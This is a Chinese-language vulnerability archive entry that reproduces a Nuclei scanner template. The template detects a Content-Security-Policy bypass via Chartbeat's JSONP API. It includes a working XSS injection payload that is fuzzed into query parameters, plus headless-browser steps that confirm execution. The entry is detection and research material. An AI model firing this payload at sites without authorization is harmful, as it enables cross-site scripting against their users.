---
title: 'chartbeat-api-csp-bypass: Content-Security-Policy Bypass - Chartbeat API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: chartbeat-api-csp-bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/chartbeat-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/mESH9tDTP2ptGTL7QIVd8OKoHNIhnHCxJfU0J_y1JjK9ZRfqs0YxygFeY72wjg0RjUHzFLcZnmL6W-0jsBhIZdvCy2kKQFzOlnFU4G98vJbiFutsVI7r
references:
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/13246306429
- https://help.chartbeat.com/hc/en-us/articles/360045337214-Guide-to-Chartbeat-APIs
- https://docs.chartbeat.com/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/zigoo0/JSONBee
---

# chartbeat-api-csp-bypass: Content-Security-Policy Bypass - Chartbeat API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mESH9tDTP2ptGTL7QIVd8OKoHNIhnHCxJfU0J_y1JjK9ZRfqs0YxygFeY72wjg0RjUHzFLcZnmL6W-0jsBhIZdvCy2kKQFzOlnFU4G98vJbiFutsVI7r) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：chartbeat-api-csp-bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: chartbeat-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Chartbeat API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,chartbeat-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "chartbeat.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: chartbeat_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.chartbeat.com/toppages/?jsonp=alert(1)-"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "chartbeat_api_csp_xss == true"
# digest: 4a0a00473045022100f96ac11d1cea13f3dd2030231f1ba4a0778b75665c4ad9435bbe8a8d93b6ce8a022040732fe1de3fbed9d4bc97e3ec2c6c694638368c0bb3c88fa4e63a4f1f7c2d47:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_chartbeat-api-csp-bypass-content-security-policy-bypass-chartbeat-api.yaml`](../../pocs/2025/2025_chartbeat-api-csp-bypass-content-security-policy-bypass-chartbeat-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/chartbeat-api-csp-bypass.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/13246306429
- https://help.chartbeat.com/hc/en-us/articles/360045337214-Guide-to-Chartbeat-APIs
- https://docs.chartbeat.com/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/zigoo0/JSONBee
